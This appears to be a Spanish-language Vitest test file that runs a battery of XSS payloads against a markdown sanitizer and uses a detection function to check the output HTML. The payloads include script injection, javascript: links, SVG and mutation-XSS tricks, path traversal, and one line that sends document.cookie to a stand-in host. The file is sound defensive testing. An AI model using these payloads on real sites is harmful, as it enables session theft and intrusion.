import { describe, expect, it } from "vitest";
import { markdownSeguro } from "../src/seguridad/markdown";

const CARGAS = {
  cuerpo: [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    '<iframe src="https://ejemplo.test"></iframe>',
    '<object data="javascript:alert(1)"></object>',
    '<embed src="data:text/html,<script>alert(1)</script>">',
    "<body onload=alert(1)>",
    '<a href="javascript:alert(1)">pulsa</a>',
    "[pulsa](javascript:alert(1))",
    "[pulsa](JaVaScRiPt:alert(1))",
    "[pulsa](  javascript:alert(1))",
    '<div onmouseover="alert(1)">texto</div>',
    '*texto* <script src="https://ejemplo.test/x.js"></script>',
    "# Titulo\n\n<script>alert(document.cookie)</script>",
    "- elemento\n\n<img src=x onerror=\"fetch('https://ejemplo.test/'+document.cookie)\">",
    "![foto](https://ejemplo.test/espia.png)",
    "![foto](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<style>@import url(https://ejemplo.test/a.css);</style>",
    '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
    '<form action="javascript:alert(1)"><button>ok</button></form>',
    '<base href="javascript:alert(1)//">',
    "<details open ontoggle=alert(1)>",
    "&lt;script&gt;alert(1)&lt;/script&gt;",
    "<<script>alert(1)//<</script>",
    '<img src="x" onerror="alert(1)" alt="a">',
    "<ScRiPt>alert(1)</ScRiPt>",
    "<xss onclick=alert(1)>click</xss>",
    "<input autofocus onfocus=alert(1)>",
    "<video><source onerror=\"alert(1)\"></video>",
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    "<xmp><img src=x onerror=alert(1)></xmp>",
    "<textarea><img src=x onerror=alert(1)></textarea>",
    "<title><img src=x onerror=alert(1)></title>",
    "<noembed><img src=x onerror=alert(1)></noembed>",
    "<plaintext><img src=x onerror=alert(1)>",
    "![a](data:image/png;base64,iVBORw0KGgo=)",
    "![a](//ejemplo.test/x.png)",
  ],
  enlaces: [
    "[a](javascript:alert(1))",
    "[a](vbscript:msgbox(1))",
    "[a](data:text/html,<script>alert(1)</script>)",
    "[a](file:///C:/Windows/win.ini)",
    "[a](<javascript:alert(1)>)",
    "[a](javascript&#58;alert(1))",
    "[a](&#106;avascript:alert(1))",
    "[a](java&#x09;script:alert(1))",
    '[a](javascript:alert(1) "titulo")',
    "[a]: javascript:alert(1)\n\n[a][]",
    "<javascript:alert(1)>",
    "[a](\u0000javascript:alert(1))",
    '[a](https://ejemplo.test/"onmouseover="alert(1))',
    "[a](https://ejemplo.test/ onclick=alert(1))",
    "[a](//ejemplo.test/x)",
    '[a](http://ejemplo.test/x"><script>alert(1)</script>)',
    "https://ejemplo.test/<script>alert(1)</script>",
    "[a](javascript:alert(1)&#x20;)",
  ],
  titulos: [
    "# <img src=x onerror=alert(1)>",
    "## <script>alert(1)</script>",
    "### [titulo](javascript:alert(1))",
    "<svg onload=alert(1)>Titulo",
    'Titulo "><script>alert(1)</script>',
    "Titulo' onmouseover='alert(1)",
    "Titulo\u202e<script>alert(1)</script>",
    "# `<script>alert(1)</script>`",
  ],
  propiedadesYaml: [
    '---\ntitulo: "<img src=x onerror=alert(1)>"\n---',
    "---\nautor: <script>alert(1)</script>\n---",
    "---\nfuente: javascript:alert(1)\n---",
    '---\nalias: ["[x](javascript:alert(1))"]\n---',
    '---\nfecha: 2026-12-11\nurl: "javascript:alert(1)"\n---',
    '---\nnota: !!js/function "function(){alert(1)}"\n---',
    '---\n"onload=alert(1)": valor\n---',
    "---\ntags:\n  - <svg onload=alert(1)>\n---",
  ],
  nombresDeArchivo: [
    "<img src=x onerror=alert(1)>.md",
    '"><script>alert(1)</script>.md',
    "javascript:alert(1).md",
    "..\\..\\secreto.md",
    "nota<svg onload=alert(1)>.md",
    "nota\u0000<script>.md",
  ],
  svgEmbebido: [
    '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
    '<svg><animate onbegin="alert(1)" attributeName="x" dur="1s"/></svg>',
    "<svg><use href=\"data:image/svg+xml,&lt;svg id='x' xmlns='http://www.w3.org/2000/svg'&gt;&lt;image href='1' onerror='alert(1)'/&gt;&lt;/svg&gt;#x\"/></svg>",
    "![svg](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)",
    "![svg](dibujo.svg)",
    '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>',
    '<svg><a xlink:href="javascript:alert(1)"><text>pulsa</text></a></svg>',
    "<svg/onload=alert(1)>",
    '<svg><script href="data:text/javascript,alert(1)"></script></svg>',
    '![x](image.svg "onload=alert(1)")',
  ],
};

const TODAS = Object.entries(CARGAS).flatMap(([categoria, lista]) =>
  lista.map((carga) => ({ categoria, carga })),
);

const ETIQUETAS_PERMITIDAS = new Set([
  "P", "BR", "STRONG", "EM", "DEL", "CODE", "PRE", "BLOCKQUOTE", "HR",
  "H1", "H2", "H3", "H4", "H5", "H6", "UL", "OL", "LI",
  "A", "IMG", "TABLE", "THEAD", "TBODY", "TR", "TH", "TD",
]);

// Devuelve los fallos de seguridad que contiene una salida HTML. Vacío = limpia.
function fallos(html: string): string[] {
  const hallazgos: string[] = [];
  if (/<(script|iframe|object|embed|svg|math|style|base|meta|form|video|input|details|noscript|xmp|textarea|title|noembed|plaintext)[\s>/]/i.test(html)) {
    hallazgos.push("etiqueta peligrosa en el HTML");
  }
  const plantilla = document.createElement("template");
  plantilla.innerHTML = html;
  for (const el of plantilla.content.querySelectorAll("*")) {
    if (!ETIQUETAS_PERMITIDAS.has(el.tagName)) hallazgos.push(`etiqueta ${el.tagName}`);
    for (const attr of Array.from(el.attributes)) {
      const nombre = attr.name.toLowerCase();
      const valor = attr.value.replace(/[\s\u0000-\u001f]/g, "").toLowerCase();
      if (nombre.startsWith("on")) hallazgos.push(`atributo ${nombre}`);
      if (/^(javascript|vbscript|data:text)/.test(valor)) hallazgos.push(`url en ${nombre}`);
      if (nombre === "src" && !/^[A-Za-z0-9_][A-Za-z0-9_\-/]*\.(png|jpe?g|gif|webp)$/i.test(attr.value)) {
        hallazgos.push("src que no es una imagen relativa");
      }
      if (nombre === "href" && !/^https?:/.test(valor)) hallazgos.push("enlace que no es http(s)");
    }
  }
  return hallazgos;
}

describe("batería XSS de markdownSeguro", () => {
  it("tiene al menos 55 cargas distintas", () => {
    expect(new Set(TODAS.map((t) => t.carga)).size).toBeGreaterThanOrEqual(55);
  });

  it.each(TODAS)("neutraliza $categoria: $carga", ({ categoria, carga }) => {
    const html = markdownSeguro(carga, { linea: categoria === "titulos" });
    expect(fallos(html)).toEqual([]);
  });

  it("conserva el formato normal", () => {
    expect(markdownSeguro("**hola**")).toContain("<strong>hola</strong>");
  });

  it("deja pasar un enlace http y quita el de otros esquemas", () => {
    expect(markdownSeguro("[web](https://ejemplo.test/a)")).toContain('href="https://ejemplo.test/a"');
    expect(markdownSeguro("[web](javascript:alert(1))")).not.toContain("href=");
  });

  it("deja pasar una imagen relativa y bloquea la remota", () => {
    expect(markdownSeguro("![foto](memoria/foto.png)")).toContain('src="memoria/foto.png"');
    expect(markdownSeguro("![foto](https://ejemplo.test/x.png)")).not.toContain("src=");
  });
});
